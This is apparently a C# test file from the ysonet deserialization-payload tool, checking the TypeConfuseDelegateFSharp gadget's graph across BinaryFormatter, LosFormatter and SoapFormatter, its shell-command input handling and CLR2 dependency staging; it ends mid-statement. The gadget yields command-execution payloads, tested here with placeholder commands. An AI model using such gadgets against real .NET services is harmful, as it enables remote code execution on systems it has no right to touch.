using System;
using System.Collections;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Reflection;
using System.Runtime.Serialization;
using System.Text;
using ysonet.Generators;
using ysonet.Helpers;
using ysonet.Helpers.Core;

namespace ysonet.Tests
{
    internal partial class Tests
    {
        private const string TcdFSharpGadget =
            "TypeConfuseDelegateFSharp";
        private const string TcdFSharpFocusedVar = "YSONET_TCD_FSHARP_FOCUSED";
        private const string TcdFSharpTargetIdentity =
            "FSharp.Core, Version=2.3.0.0, Culture=neutral, "
            + "PublicKeyToken=b03f5f7f11d50a3a";
        private const string TcdFSharpToolIdentity =
            "FSharp.Core, Version=4.3.1.0, Culture=neutral, "
            + "PublicKeyToken=b03f5f7f11d50a3a";
        private const string TcdFSharpFromFunctions =
            "Microsoft.FSharp.Collections.HashIdentity+FromFunctions@35";
        private const string TcdFSharpFromConverter =
            "<StartupCode$FSharp-Core>.$Prim-types+FromConverter@3114";
        private const string TcdFSharpAdapt =
            "Microsoft.FSharp.Core.OptimizedClosures+Adapt@3006";
        private const string TcdFSharpInvoke =
            "Microsoft.FSharp.Core.OptimizedClosures+Invoke@3000";
        private const string TcdFSharpBinaryDynamic =
            "Microsoft.FSharp.Core.Operators+OperatorIntrinsics+BinaryDynamicImpl@5136";

        // ---- the two capability tokens this module owns -------------------------
        //
        // These module-specific capability tokens are marked before they are queried.
        //
        // MARKING HAPPENS BEFORE ANYTHING QUERIES THE TOKEN, and that order is the whole
        // point. Resolve() caches Unknown for a token with no registered probe, CanRun then
        // treats Unknown as "run the row", and the Mark that would have set a terminal state
        // never happens - so a gate that is merely resolved first is not a gate at all.
        private const string TcdFSharpDependencyCapability =
            "tcd-fsharp-clr2-dependency";
        private const string TcdFSharpDependencyNotAmbientCapability =
            "tcd-fsharp-clr2-dependency-not-ambient";

        private static bool _tcdFSharpDependencyMarked;
        private static bool _tcdFSharpNotAmbientMarked;

        // Where the packaged CLR2 dependency really is, asked of the product rather than
        // rebuilt here. The generator reads the packaged dependency through the same
        // shared resolver, so a staging change can never leave the
        // tests measuring a different file from the one the gadget uses.
        private static string TcdFSharpDependencyPath()
        {
            return TypeConfuseDelegateFSharpGenerator.TargetDependencyPath();
        }

        // Present only when the packaged file exists AND its inspected identity is exactly
        // the one the payload names. A wrong or unreadable file is genuinely absent: every
        // row gated on this needs the exact assembly, not a file with the right name.
        private static bool TcdFSharpDependencyIsAvailable(string row)
        {
            if (!_tcdFSharpDependencyMarked)
            {
                _tcdFSharpDependencyMarked = true;
                CapabilityResult probed = TestEnvironment.ProbeExactAssemblyDependency(
                    TcdFSharpDependencyCapability, TcdFSharpDependencyPath(),
                    TcdFSharpTargetIdentity);
                // Unknown would RUN the row, and a row that cannot read the dependency can
                // only fail for an environmental reason. Keep the state terminal.
                TestEnvironment.Mark(TcdFSharpDependencyCapability,
                    probed.State == CapabilityState.Present
                        ? CapabilityState.Present : CapabilityState.Absent,
                    probed.Evidence);
            }
            return TestEnvironment.CanRun(TcdFSharpDependencyCapability, row);
        }

        // The separate question the exact-local staging proof depends on: the target
        // assembly must NOT already be resolvable from a machine-wide store, or "the staged
        // file won the bind" is a claim about this machine rather than about the staging.
        // Both generations keep their own GAC root, and an MSIL assembly installed for one
        // is not visible to the other, so both are inspected.
        private static bool TcdFSharpDependencyIsNotAmbient(string row)
        {
            if (!_tcdFSharpNotAmbientMarked)
            {
                _tcdFSharpNotAmbientMarked = true;
                string windows = Environment.GetFolderPath(
                    Environment.SpecialFolder.Windows);
                string clr2Gac = Path.Combine(Path.Combine(Path.Combine(windows,
                    "assembly"), "GAC_MSIL"), "FSharp.Core");
                string clr4Gac = Path.Combine(Path.Combine(Path.Combine(Path.Combine(
                    windows, "Microsoft.NET"), "assembly"), "GAC_MSIL"), "FSharp.Core");
                string found = TcdFSharpAmbientGacVersion(clr2Gac)
                    ?? TcdFSharpAmbientGacVersion(clr4Gac);
                if (found == null)
                    TestEnvironment.Mark(TcdFSharpDependencyNotAmbientCapability,
                        CapabilityState.Present,
                        "neither assembly cache holds FSharp.Core 2.3.0.0, so a local bind "
                            + "is the only way the child can resolve it");
                else
                    TestEnvironment.Mark(TcdFSharpDependencyNotAmbientCapability,
                        CapabilityState.Absent,
                        "an assembly cache already holds " + found
                            + ", so a local-bind claim could not be told apart from a "
                            + "machine-wide one");
            }
            return TestEnvironment.CanRun(TcdFSharpDependencyNotAmbientCapability, row);
        }

        // The cache directory name carries the version, so no assembly is loaded to answer
        // this. Returns the matching directory or null.
        private static string TcdFSharpAmbientGacVersion(string cacheDirectory)
        {
            if (!Directory.Exists(cacheDirectory)) return null;
            foreach (string entry in Directory.GetDirectories(cacheDirectory))
            {
                string name = Path.GetFileName(entry);
                if (name != null && name.StartsWith("2.3.0.0__",
                    StringComparison.OrdinalIgnoreCase))
                    return "FSharp.Core 2.3.0.0 at " + entry;
            }
            return null;
        }

        // The module's whole row list, in one place, so the focused gate below and the
        // ordinary suite can never drift apart. Reached from Tests.cs.
        //
        // Every row but the last is local: it generates bytes, reads them back, or asks a
        // reference-only metadata question. The last one FIRES - it launches CLR2 and CLR4
        // victims that really start processes - so it follows the same rule a public fire
        // row does and belongs to the opt-in FULL tier.
        private static void RunTypeConfuseDelegateFSharpTests(TestRunOptions options)
        {
            Run("FSharp equality-comparer TCD gadget has one exact Framework contract",
                TypeConfuseDelegateFSharpDeclaresItsContract);
            Run("FSharp equality-comparer graph is exact in raw and minified BF/Soap/Los",
                TypeConfuseDelegateFSharpGraphIsVisible);
            Run("FSharp equality-comparer keeps every shell-command boundary explicit",
                TypeConfuseDelegateFSharpInputBoundaries);
            Run("FSharp equality-comparer maps metadata without rewriting operator text",
                TypeConfuseDelegateFSharpPreservesOperatorText);
            Run("FSharp direct-SOAP writer constraint and remaining exclusions are measured",
                TypeConfuseDelegateFSharpFormatterAudit);
            Run("FSharp exact CLR2 dependency staging rejects every ambiguous dependency",
                TypeConfuseDelegateFSharpDependencyContract);
            Run("FSharp equality-comparer TCD gadget is publicly listed",
                TypeConfuseDelegateFSharpIsPubliclyListed);

            if (options != null && options.Full)
                Run("FSharp equality-comparer generates inertly and fires every advertised cell",
                    TypeConfuseDelegateFSharpRuntimeContract);
        }

        // The focused gate for this module alone, reached through the artifact-free
        // RunPrivateEntryPoint hook in the public Tests.cs. It asks for the FULL row as
        // well, because a focused run of a gadget exists to prove its real effect.
        private static int RunTypeConfuseDelegateFSharpFocused()
        {
            SweepStaleTestArtifacts();
            FireBackend.Select(ResolveTestArtifactDir());
            RunTypeConfuseDelegateFSharpTests(new TestRunOptions { Full = true });
            Console.Error.WriteLine();
            TestEnvironment.WriteReport(Console.Error);
            Console.Error.WriteLine();
            Console.Error.WriteLine("Passed: " + _passed + "  Failed: " + _failed
                + "  Environment-skipped: " + TestEnvironment.EnvironmentSkipCount);
            RemoveEmptyRunDirectories();
            return TestEnvironment.ExitCode(_failed);
        }

        private static void TypeConfuseDelegateFSharpDeclaresItsContract()
        {
            IGenerator gadget = Gadget(TcdFSharpGadget);
            AssertEqual(CommandInputType.ShellCommand, gadget.CommandInput(),
                "the gadget takes a shell command");
            AssertTrue(gadget.SupportsLegacyFx(),
                "--legacyfx is accepted as a redundant CLR2 request");
            AssertEqual(0, gadget.Variants().Count,
                "the FSharp graph is a separate gadget, not a variant");
            AssertTrue(gadget.Options() == null,
                "the first public profile has no gadget-specific options");
            AssertEqual("James Forshaw, Soroush Dalili", gadget.Finders(),
                "the primitive and the FSharp composition both retain finder credit");
            AssertEqual("Soroush Dalili", gadget.Contributors(),
                "the implementation credit remains explicit");

            AssertEqual(3, gadget.SupportedFormatters().Count,
                "only effect-proved formatters are advertised");
            AssertTrue(gadget.IsSupported(Formatters.BinaryFormatter),
                "BinaryFormatter is advertised");
            AssertTrue(gadget.IsSupported(Formatters.LosFormatter),
                "LosFormatter is advertised");
            AssertTrue(gadget.IsSupported(Formatters.SoapFormatter),
                "SoapFormatter is advertised after direct-document effect proof");
            AssertTrue(!gadget.IsSupported(Formatters.NetDataContractSerializer),
                "NetDataContractSerializer remains an independently audited exclusion");

            List<string> labels = gadget.Labels();
            AssertEqual(1, labels.Count, "the gadget declares exactly one label");
            AssertTrue(labels.Contains(GadgetTags.Independent),
                "the graph is independent of a bridge gadget");
            AssertTrue(!labels.Contains(GadgetTags.Private),
                "the published gadget has no private label");

            GadgetFacetSet facets = gadget.Facets();
            AssertTrue(facets.Kinds.Contains(PayloadKind.CodeExecution),
                "the facet records command execution");
            AssertTrue(facets.Requirements.Contains(GadgetRequirement.ExtraAssembly),
                "FSharp.Core is an extra target assembly");
            AssertTrue(facets.Requirements.Contains(GadgetRequirement.NetFramework),
                "the graph is .NET Framework-specific");
            string[] expectedVersions = RuntimeVersion.Range(
                RuntimeVersion.NetFx20, RuntimeVersion.NetFx481);
            AssertEqual(expectedVersions.Length, facets.Versions.Count,
                "the runtime claim is the contiguous measured Framework range");
            for (int i = 0; i < expectedVersions.Length; i++)
                AssertEqual(expectedVersions[i], facets.Versions[i],
                    "the measured Framework range stays ordered at index " + i);

            string info = gadget.AdditionalInfo();
            AssertTrue(info.Contains(TcdFSharpTargetIdentity),
                "help names the exact target dependency");
            AssertTrue(info.IndexOf("CLR2", StringComparison.OrdinalIgnoreCase) >= 0,
                "help names the automatic CLR2 self-test route");
            AssertTrue(info.IndexOf("no Workflow", StringComparison.OrdinalIgnoreCase) >= 0,
                "help states that no Workflow compatibility setting is needed");
            AssertTrue(info.IndexOf("3.5", StringComparison.OrdinalIgnoreCase) >= 0
                && info.IndexOf("Soap", StringComparison.OrdinalIgnoreCase) >= 0,
                "help names SoapFormatter's separate .NET Framework 3.5 floor");
        }

        private static void TypeConfuseDelegateFSharpIsPubliclyListed()
        {
            AssertTrue(Has(GadgetRegistry.GetGadgetNames(), TcdFSharpGadget),
                "present in the default gadget listing");
            AssertTrue(Has(GadgetRegistry.GetGadgetNames(true), TcdFSharpGadget),
                "present with includePrivate");
            AssertTrue(!PrivateModulePolicy.IsPrivate(
                    GadgetRegistry.CreateGadgetInstance(TcdFSharpGadget)),
                "reads as public");
            AssertTrue(GadgetRegistry.GadgetExists(TcdFSharpGadget),
                "resolves by name with no flag at all");

            AssertTrue(Has(GadgetRegistry.GetGadgetNames(), "TypeConfuseDelegate"),
                "the public TypeConfuseDelegate gadget is still listed");
        }

        private static void TypeConfuseDelegateFSharpGraphIsVisible()
        {
            const string executable = "z_tcd_fsharp_graph.exe";
            const string arguments = "a_tcd_fsharp_graph_argument";

            foreach (string formatter in new[]
            {
                Formatters.BinaryFormatter,
                Formatters.LosFormatter,
            })
            {
                foreach (bool minify in new[] { false, true })
                {
                    RunResult generated = GenerateTcdFSharp(formatter, minify,
                        executable + " " + arguments, true, false);
                    string cell = formatter + (minify ? " minified" : " raw");
                    AssertTrue(generated.Success, cell + " graph generates: "
                        + generated.ErrorMessage);
                    if (!generated.Success) continue;

                    byte[] binary = TcdFSharpBinaryGraph(formatter, generated.Raw);
                    AssertTcdFSharpWireIdentities(binary, cell);
                    TcdFSharpDictionaryCapture root = CaptureTcdFSharpGraph(binary);
                    AssertTcdFSharpGraph(root, executable, arguments, cell);
                }
            }

            foreach (bool minify in new[] { false, true })
            {
                string cell = "SoapFormatter" + (minify ? " minified" : " raw");
                RunResult generated = GenerateTcdFSharp(Formatters.SoapFormatter,
                    minify, executable + " " + arguments, true, false);
                AssertTrue(generated.Success,
                    cell + " graph generates: " + generated.ErrorMessage);
                if (generated.Success)
                    AssertTcdFSharpSoapGraph(
                        Encoding.UTF8.GetString(Bytes(generated.Raw)),
                        executable, arguments, cell);
            }
        }

        private static void TypeConfuseDelegateFSharpInputBoundaries()
        {
            bool nullRejected = false;
            try
            {
                new TypeConfuseDelegateFSharpGenerator().Generate(
                    Formatters.BinaryFormatter, null);
            }
            catch (ArgumentNullException) { nullRejected = true; }
            AssertTrue(nullRejected, "a null InputArgs is rejected before graph construction");

            bool nullFormatterRejected = false;
            try
            {
                new TypeConfuseDelegateFSharpGenerator().Generate(
                    null, TcdFSharpInput("cmd.exe", true, false, false));
            }
            catch (ArgumentNullException ex)
            {
                nullFormatterRejected = ex.ParamName == "formatter";
            }
            AssertTrue(nullFormatterRejected,
                "a null formatter is rejected at the generator boundary");

            foreach (string emptyCommand in new string[] { null, "" })
            {
                bool emptyRejected = false;
                try
                {
                    new TypeConfuseDelegateFSharpGenerator().Generate(
                        Formatters.BinaryFormatter,
                        TcdFSharpInput(emptyCommand, false, false, false));
                }
                catch (ArgumentException ex)
                {
                    emptyRejected = ex.Message.IndexOf("non-empty shell command",
                        StringComparison.Ordinal) >= 0;
                }
                AssertTrue(emptyRejected,
                    "a null or empty ordinary command is rejected before shell wrapping");
            }

            RunResult unsupported = GenerateTcdFSharp(
                Formatters.NetDataContractSerializer, false,
                "cmd.exe /c exit 0", true, false);
            AssertTrue(!unsupported.Success && unsupported.ErrorMessage.IndexOf(
                "not supported", StringComparison.OrdinalIgnoreCase) >= 0,
                "an unsupported formatter fails with a precise boundary error");

            InputArgs implicitLegacy = TcdFSharpInput("z.exe a", true, false, false);
            InputArgs explicitLegacy = TcdFSharpInput("z.exe a", true, false, false);
            explicitLegacy.LegacyFx = true;
            RunResult implicitPayload = RunTcdFSharpRequest(
                Formatters.BinaryFormatter, implicitLegacy);
            RunResult explicitPayload = RunTcdFSharpRequest(
                Formatters.BinaryFormatter, explicitLegacy);
            AssertTrue(implicitPayload.Success && explicitPayload.Success,
                "implicit and explicit CLR2 payloads both generate: implicit="
                    + implicitPayload.ErrorMessage + " explicit=" + explicitPayload.ErrorMessage);
            if (implicitPayload.Success && explicitPayload.Success)
            {
                AssertTrue(BytesEqual(Bytes(implicitPayload.Raw), Bytes(explicitPayload.Raw)),
                    "explicit --legacyfx is byte-identical to the correct default");
            }
            AssertTrue(!implicitLegacy.LegacyFx,
                "forcing CLR2 identities happens on a deep copy of the caller input");

            AssertTcdFSharpInputPair("one_part_tcd_fsharp.exe", true,
                "one_part_tcd_fsharp.exe", "", "a one-part raw command");
            AssertTcdFSharpInputPair("echo normal_tcd_fsharp", false,
                "cmd", "/c echo normal_tcd_fsharp",
                "an ordinary shell command wrapped by cmd /c");
            AssertTcdFSharpInputPair("same_tcd_fsharp same_tcd_fsharp", true,
                "same_tcd_fsharp", "same_tcd_fsharp",
                "equal executable and argument text");
            AssertTcdFSharpInputPair("z_tcd_fsharp.exe a_tcd_fsharp", true,
                "z_tcd_fsharp.exe", "a_tcd_fsharp",
                "a reverse-lexical executable and argument pair");
            AssertTcdFSharpInputPair("unicode_tcd.exe \u0410\u0440\u0433\u0443\u043c\u0435\u043d\u0442 \"two words\"", true,
                "unicode_tcd.exe", "\u0410\u0440\u0433\u0443\u043c\u0435\u043d\u0442 \"two words\"",
                "Unicode, quotes, and spaces in the argument string");
            AssertTcdFSharpInputPair("a a\u00ad", true, "a", "a\u00ad",
                "ordinally distinct strings that current-culture comparison can collapse");

            string commandFile = TestArtifactPath("tcd_fsharp_command.txt");
            try
            {
                File.WriteAllText(commandFile, "file_tcd.exe --flag \"sp ace\"",
                    new UTF8Encoding(false));
                InputArgs fromFileArgs = TcdFSharpInput(commandFile, true, false, false);
                RunResult fromFile = RunTcdFSharpRequest(
                    Formatters.BinaryFormatter, fromFileArgs);
                AssertTrue(fromFile.Success,
                    "the command-from-file branch generates: " + fromFile.ErrorMessage);
                if (fromFile.Success)
                {
                    TcdFSharpDictionaryCapture root = CaptureTcdFSharpGraph(
                        TcdFSharpBinaryGraph(Formatters.BinaryFormatter, fromFile.Raw));
                    AssertTcdFSharpDictionaryPair(root, "file_tcd.exe",
                        "--flag \"sp ace\"", "the command-from-file branch");
                }
            }
            finally { SafeDelete(commandFile); }

            string emptyCommandFile = TestArtifactPath(
                "tcd_fsharp_empty_command.txt");
            try
            {
                File.WriteAllText(emptyCommandFile, "", new UTF8Encoding(false));
                RunResult emptyFile = GenerateTcdFSharp(
                    Formatters.BinaryFormatter, false,
                    emptyCommandFile, true, false);
                AssertTrue(!emptyFile.Success && emptyFile.ErrorMessage.IndexOf(
                        "non-empty shell command", StringComparison.Ordinal) >= 0,
                    "an existing empty command file is rejected instead of executed as a path");
            }
            finally { SafeDelete(emptyCommandFile); }
        }

        private static void TypeConfuseDelegateFSharpPreservesOperatorText()
        {
            const string executable =
                "operator-FromFunctions@33-FSharp.Core,Version=4.3.1.0.exe";
            const string arguments =
                "prefix <StartupCode$FSharp-Core>.$Prim-types+FromConverter@3146 "
                + "Microsoft.FSharp.Core.OptimizedClosures+Adapt@3034 suffix";

            foreach (string formatter in new[]
            {
                Formatters.BinaryFormatter,
                Formatters.LosFormatter,
            })
            {
                foreach (bool minify in new[] { false, true })
                {
                    RunResult generated = GenerateTcdFSharp(formatter, minify,
                        executable + " " + arguments, true, false);
                    string cell = formatter + (minify ? " minified" : " raw");
                    AssertTrue(generated.Success, cell + " operator-text payload generates: "
                        + generated.ErrorMessage);
                    if (!generated.Success) continue;

                    byte[] binary = TcdFSharpBinaryGraph(formatter, generated.Raw);
                    AssertTrue(IndexOfUtf8(binary, executable) >= 0,
                        cell + " preserves the executable byte-for-byte");
                    AssertTrue(IndexOfUtf8(binary, arguments) >= 0,
                        cell + " preserves the argument string byte-for-byte");
                    TcdFSharpDictionaryCapture root = CaptureTcdFSharpGraph(binary);
                    AssertTcdFSharpDictionaryPair(root, executable, arguments,
                        cell + " metadata-only mapping");
                }
            }

            foreach (bool minify in new[] { false, true })
            {
                string cell = "SoapFormatter" + (minify ? " minified" : " raw");
                RunResult generated = GenerateTcdFSharp(Formatters.SoapFormatter,
                    minify, executable + " " + arguments, true, false);
                AssertTrue(generated.Success,
                    cell + " operator-text payload generates: "
                        + generated.ErrorMessage);
                if (generated.Success)
                    AssertTcdFSharpSoapGraph(
                        Encoding.UTF8.GetString(Bytes(generated.Raw)),
                        executable, arguments, cell + " metadata-only mapping");
            }
        }

        private static void TypeConfuseDelegateFSharpFormatterAudit()
        {
            object soapGraph = BuildTcdFSharpAuthoringGraph(
                "tcd_fsharp_soap_audit_missing.exe", "argument");
            bool soapRejected = false;
            string soapRejection = null;
            try
            {
                using (var stream = new MemoryStream())
                {
                    var formatter = new System.Runtime.Serialization.Formatters.Soap.SoapFormatter();
                    formatter.Binder = NewTcdFSharpWritingBinder();
                    formatter.Serialize(stream, soapGraph);
                }
            }
            catch (SerializationException ex)
            {
                soapRejected = true;
                soapRejection = ex.Message;
            }
            AssertTrue(soapRejected && soapRejection != null
                && soapRejection.IndexOf("does not support serializing Generic Types",
                    StringComparison.OrdinalIgnoreCase) >= 0
                && soapRejection.Contains("FromFunctions@33"),
                "SoapFormatter's stock graph writer rejection explains the separate "
                    + "direct alias-authored document: "
                    + soapRejection);

            string ndcsMissingExecutable = "ysonet_tcd_fsharp_ndcs_"
                + Guid.NewGuid().ToString("N") + ".exe";
            object ndcsGraph = BuildTcdFSharpAuthoringGraph(
                ndcsMissingExecutable, "argument");
            byte[] ndcs;
            using (var stream = new MemoryStream())
            {
                var formatter = new NetDataContractSerializer();
                formatter.Binder = NewTcdFSharpWritingBinder();
                formatter.Serialize(stream, ndcsGraph);
                ndcs = stream.ToArray();
            }
            string ndcsText = Encoding.UTF8.GetString(ndcs);
            AssertTrue(ndcsText.Contains(TcdFSharpTargetIdentity),
                "NDCS consults the writing binder for part of the FSharp graph");
            AssertTrue(ndcsText.Contains(
                "TypeConfuseDelegateFSharpGenerator"),
                "NDCS still exposes a generation-only proxy type");

            bool publicMemberRejected = false;
            try
            {
                new System.Xml.Serialization.XmlSerializer(soapGraph.GetType());
            }
            catch (InvalidOperationException) { publicMemberRejected = true; }
            AssertTrue(publicMemberRejected,
                "a public-member serializer cannot construct the private marshal root");

            const string runtimeLabel = "FSharp formatter exclusion CLR2 reads";
            if (!TestEnvironment.CanRun(TestEnvironment.Clr2Runtime, runtimeLabel)) return;
            if (!TcdFSharpDependencyIsAvailable(runtimeLabel)) return;

            if (TestEnvironment.CanRun(TestEnvironment.NetFx3xReferenceAssemblies,
                "FSharp NDCS exclusion CLR2 reads"))
            {
                // NDCS first exists in the 3.0 lane. Audit both applicable CLR2
                // framework surfaces instead of treating one shared CLR version as proof
                // that the 3.0 and 3.5 reference/reader sets behave identically.
                for (int laneIndex = 1; laneIndex <= 2; laneIndex++)
                {
                    LegacyClrLane lane = LegacyClrLane.All[laneIndex];
                    string ndcsChild = LegacyClrChild.EnsureBuilt(lane);
                    AssertTrue(ndcsChild != null,
                        "the " + lane.Label + " NDCS audit child builds: "
                            + LegacyClrChild.LastError);
                    if (ndcsChild == null) continue;
                    string ndcsOutput = RunTcdFSharpAuditDocument(ndcsChild,
                        Formatters.NetDataContractSerializer, ndcs,
                        "ndcs_" + lane.Tag);
                    AssertTcdFSharpFormatterRejectedOnClr2(ndcsOutput,
                        "NetDataContractSerializer on " + lane.Label);
                }
            }
            LegacyClrChild.Cleanup();
        }

        private static object BuildTcdFSharpAuthoringGraph(string executable,
            string arguments)
        {
            MethodInfo build = typeof(TypeConfuseDelegateFSharpGenerator)
                .GetMethod("BuildGraph", BindingFlags.Static | BindingFlags.NonPublic);
            AssertTrue(build != null,
                "the formatter audit can reach the generator-local graph builder");
            return build.Invoke(null, new object[] { executable, arguments });
        }

        private static SerializationBinder NewTcdFSharpWritingBinder()
        {
            Type binder = typeof(TypeConfuseDelegateFSharpGenerator)
                .GetNestedType("FSharp20WritingBinder", BindingFlags.NonPublic);
            AssertTrue(binder != null,
                "the formatter audit can reach the strict writing binder");
            return (SerializationBinder)Activator.CreateInstance(binder, true);
        }

        private static string RunTcdFSharpAuditDocument(string child,
            string formatter, byte[] document, string suffix)
        {
            string path = TestArtifactPath("tcd_fsharp_formatter_audit_"
                + suffix + ".bin");
            try
            {
                File.WriteAllBytes(path, document);
                return LegacyClrChild.Run(child, formatter, path, null, false,
                    MarkerWaitMs, new[]
                    {
                        new Clr2SelfTestDependency(
                            TcdFSharpDependencyPath(),
                            TcdFSharpTargetIdentity, "FSharp.Core.net20.dll"),
                    });
            }
            finally { SafeDelete(path); }
        }

        private static void AssertTcdFSharpFormatterRejectedOnClr2(
            string output, string formatter)
        {
            AssertTrue(LegacyReportsClr2(output),
                formatter + " exclusion was measured on CLR2");
            AssertTrue(TcdFSharpOutputHasLine(output, "done=1"),
                formatter + " exclusion child completed: " + output);
            AssertTcdFSharpLegacyDependencyLedger(output, formatter);
            string error = LegacyValue(output, "error=");
            AssertTrue(error != null && error.StartsWith(
                    "System.Runtime.Serialization.SerializationException:",
                    StringComparison.Ordinal)
                && error.IndexOf("'EndElement' 'f'", StringComparison.Ordinal) >= 0
                && error.IndexOf(
                    "http://schemas.datacontract.org/2004/07/Microsoft.FSharp.Core",
                    StringComparison.Ordinal) >= 0
                && error.IndexOf("Expecting element 'f'.",
                    StringComparison.Ordinal) >= 0,
                formatter + " has the measured incomplete-map rejection: " + error);
            AssertTrue(output.IndexOf("Win32Exception", StringComparison.Ordinal) < 0,
                formatter + " rejects before reaching Process.Start");
        }

        private static void AssertTcdFSharpLegacyDependencyLedger(
            string output, string cell)
        {
            string exactLocal = "dependencyLoaded=" + TcdFSharpTargetIdentity + "|local";
            string exactGac = "dependencyLoaded=" + TcdFSharpTargetIdentity + "|gac";
            AssertTrue(TcdFSharpOutputHasLine(output, exactLocal)
                    || TcdFSharpOutputHasLine(output, exactGac),
                cell + " loaded exact FSharp.Core 2.3 in the LEGACY child: " + output);
            string loadedPrefix = "loaded=FSharp.Core|2.3.0.0|";
            AssertTrue(output.IndexOf(loadedPrefix + "local|" + TcdFSharpTargetIdentity,
                    StringComparison.Ordinal) >= 0
                || output.IndexOf(loadedPrefix + "gac|" + TcdFSharpTargetIdentity,
                    StringComparison.Ordinal) >= 0,
                cell + " full LEGACY ledger contains exact FSharp.Core 2.3: " + output);
            AssertTrue(output.IndexOf("loaded=FSharp.Core|4.3.1.0|",
                    StringComparison.Ordinal) < 0
                && output.IndexOf("dependencyMissing=" + TcdFSharpTargetIdentity,
                    StringComparison.Ordinal) < 0,
                cell + " LEGACY ledger contains no tool-side or missing FSharp.Core");
        }

        private static void TypeConfuseDelegateFSharpDependencyContract()
        {
            foreach (Assembly loaded in AppDomain.CurrentDomain.GetAssemblies())
            {
                if (!string.Equals(loaded.GetName().Name, "FSharp.Core",
                    StringComparison.Ordinal)) continue;
                AssertEqual(TcdFSharpToolIdentity, loaded.FullName,
                    "the tool AppDomain binds only the compile-time FSharp.Core assembly");
            }

            string missingRoot = TestArtifactPath("tcd_fsharp_dependency_missing");
            SafeDeleteDir(missingRoot);
            try
            {
                bool missingRejected = false;
                try
                {
                    Clr2SelfTestDependency.StageAll(new[]
                    {
                        new Clr2SelfTestDependency(
                            Path.Combine(missingRoot, "not-there.dll"),
                            TcdFSharpTargetIdentity, "FSharp.Core.net20.dll"),
                    }, missingRoot);
                }
                catch (FileNotFoundException ex)
                {
                    missingRejected = ex.Message.Contains(TcdFSharpTargetIdentity);
                }
                AssertTrue(missingRejected,
                    "a missing exact dependency is rejected with its identity named");
            }
            finally { SafeDeleteDir(missingRoot); }

            string wrongRoot = TestArtifactPath("tcd_fsharp_dependency_wrong");
            SafeDeleteDir(wrongRoot);
            try
            {
                bool wrongRejected = false;
                try
                {
                    Clr2SelfTestDependency.StageAll(new[]
                    {
                        new Clr2SelfTestDependency(
                            typeof(GenericGenerator).Assembly.Location,
                            TcdFSharpTargetIdentity, "FSharp.Core.net20.dll"),
                    }, wrongRoot);
                }
                catch (InvalidOperationException ex)
                {
                    wrongRejected = ex.Message.IndexOf("identity mismatch",
                        StringComparison.OrdinalIgnoreCase) >= 0;
                }
                AssertTrue(wrongRejected,
                    "a wrong managed dependency is rejected before child launch");
            }
            finally { SafeDeleteDir(wrongRoot); }

            if (!TcdFSharpDependencyIsAvailable(
                "exact CLR2 dependency staging positives")) return;

            string source = TcdFSharpDependencyPath();
            AssertTcdFSharpTargetAssemblyShape(source);
            string positiveRoot = TestArtifactPath("tcd_fsharp_dependency_positive");
            SafeDeleteDir(positiveRoot);
            try
            {
                Clr2SelfTestDependency.StageAll(new[]
                {
                    new Clr2SelfTestDependency(source, TcdFSharpTargetIdentity,
                        "FSharp.Core.net20.dll"),
                }, positiveRoot);
                string staged = Path.Combine(Path.Combine(positiveRoot,
                    Clr2SelfTestDependency.DirectoryName), "FSharp.Core.net20.dll");
                AssertTrue(File.Exists(staged),
                    "the dependency is copied only into the isolated dependency directory");
                AssertEqual(TcdFSharpTargetIdentity,
                    AssemblyName.GetAssemblyName(staged).FullName,
                    "the staged file retains the exact declared identity");
                string manifest = File.ReadAllText(Path.Combine(positiveRoot,
                    Clr2SelfTestDependency.ManifestFileName), Encoding.UTF8);
                AssertEqual(TcdFSharpTargetIdentity + "\tFSharp.Core.net20.dll"
                    + Environment.NewLine, manifest,
                    "the child manifest records the exact identity and local file name");
            }
            finally { SafeDeleteDir(positiveRoot); }

            string duplicateIdentityRoot = TestArtifactPath(
                "tcd_fsharp_dependency_duplicate_identity");
            SafeDeleteDir(duplicateIdentityRoot);
            try
            {
                bool duplicateRejected = false;
                try
                {
                    Clr2SelfTestDependency.StageAll(new[]
                    {
                        new Clr2SelfTestDependency(source, TcdFSharpTargetIdentity,
                            "first.dll"),
                        new Clr2SelfTestDependency(source, TcdFSharpTargetIdentity,
                            "second.dll"),
                    }, duplicateIdentityRoot);
                }
                catch (InvalidOperationException ex)
                {
                    duplicateRejected = ex.Message.IndexOf("Duplicate CLR2 dependency identity",
                        StringComparison.Ordinal) >= 0;
                }
                AssertTrue(duplicateRejected,
                    "duplicate dependency identities are rejected before child launch");
            }
            finally { SafeDeleteDir(duplicateIdentityRoot); }

            string duplicateNameRoot = TestArtifactPath(
                "tcd_fsharp_dependency_duplicate_name");
            SafeDeleteDir(duplicateNameRoot);
            try
            {
                bool duplicateRejected = false;
                string product = typeof(GenericGenerator).Assembly.Location;
                string productIdentity = AssemblyName.GetAssemblyName(product).FullName;
                try
                {
                    Clr2SelfTestDependency.StageAll(new[]
                    {
                        new Clr2SelfTestDependency(source, TcdFSharpTargetIdentity,
                            "same.dll"),
                        new Clr2SelfTestDependency(product, productIdentity, "same.dll"),
                    }, duplicateNameRoot);
                }
                catch (InvalidOperationException ex)
                {
                    duplicateRejected = ex.Message.IndexOf("Duplicate CLR2 dependency staged name",
                        StringComparison.Ordinal) >= 0;
                }
                AssertTrue(duplicateRejected,
                    "duplicate staged file names are rejected before child launch");
            }
            finally { SafeDeleteDir(duplicateNameRoot); }

            AssertTcdFSharpChildDependencyTampering(source);
            AssertTcdFSharpMissingAndWrongDependencyNegatives();
        }

        private static void AssertTcdFSharpChildDependencyTampering(string source)
        {
            const string label = "exact dependency child-side tamper rejection";
            if (!TestEnvironment.CanRun(TestEnvironment.Clr2Runtime, label)) return;

            string product = typeof(GenericGenerator).Assembly.Location;
            string clr2Framework = LegacyClrLane.Clr2FrameworkDir();
            string wrongIdentity = clr2Framework == null ? null
                : Path.Combine(clr2Framework, "System.dll");
            AssertTrue(wrongIdentity != null && File.Exists(wrongIdentity),
                "the child-side identity-mismatch fixture is a readable CLR2 assembly");
            if (wrongIdentity == null || !File.Exists(wrongIdentity)) return;
            var cases = new[]
            {
                new TcdFSharpDependencyTamperCase("missing-file",
                    "staged dependency is missing", delegate(string applicationDirectory)
                    {
                        File.Delete(TcdFSharpStagedDependencyPath(applicationDirectory));
                    }),
                new TcdFSharpDependencyTamperCase("identity-mismatch",
                    "staged dependency identity mismatch", delegate(string applicationDirectory)
                    {
                        File.Copy(wrongIdentity,
                            TcdFSharpStagedDependencyPath(applicationDirectory), true);
                    }),
                new TcdFSharpDependencyTamperCase("duplicate-identity",
